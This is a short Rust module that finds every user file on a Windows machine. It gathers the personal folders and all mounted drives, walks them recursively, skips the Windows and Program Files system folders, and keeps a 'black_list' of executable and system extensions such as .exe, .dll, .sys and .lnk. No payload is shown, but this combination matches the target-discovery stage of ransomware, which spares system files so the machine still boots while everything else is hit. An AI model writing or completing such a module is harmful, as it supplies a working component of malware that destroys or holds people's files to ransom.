// pkg/mod.rs
use walkdir::WalkDir;
use std::path::{Path, PathBuf};
use sysinfo::Disks;

pub fn drive_roots() -> Vec<PathBuf> {
    Disks::new_with_refreshed_list()
        .list()
        .iter()
        .map(|d| d.mount_point().to_path_buf())
        .collect()
}

pub fn collect_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    for d in [
        dirs::desktop_dir(),
        dirs::document_dir(),
        dirs::download_dir(),
        dirs::picture_dir(),
        dirs::video_dir(),
        dirs::audio_dir(),
        dirs::data_dir(),
        dirs::data_local_dir(),
    ].into_iter().flatten() {
        roots.push(d);
    }
    roots.extend(drive_roots());
    roots.sort();
    roots.dedup();
    roots
}

pub fn is_excluded_dir(p: &Path) -> bool {
    let s = p.to_string_lossy().to_lowercase();
    s.contains(r"\windows")
        || s.contains(r"\program files")
        || s.contains(r"\$recycle.bin")
        || s.contains(r"\system volume information")
}

pub fn discover_files() -> Vec<PathBuf> {
    let mut files = Vec::new();
    for root in collect_roots() {
        if !root.exists() { continue; }
        for entry in WalkDir::new(&root)
            .follow_links(false)
            .into_iter()
            .filter_entry(|e| !is_excluded_dir(e.path()))
            .flatten()
        {
            if entry.file_type().is_file() {
                files.push(entry.into_path());
            }
        }
    }
    files
}

pub fn black_list() -> Vec<String> {
    vec![
        ".exe", ".sys", ".dll", ".lnk", ".ini", ".inf",
        ".cab", ".bat", ".cmd", ".ps1", ".drv", ".ico", ".scr",
    ].into_iter().map(String::from).collect()
}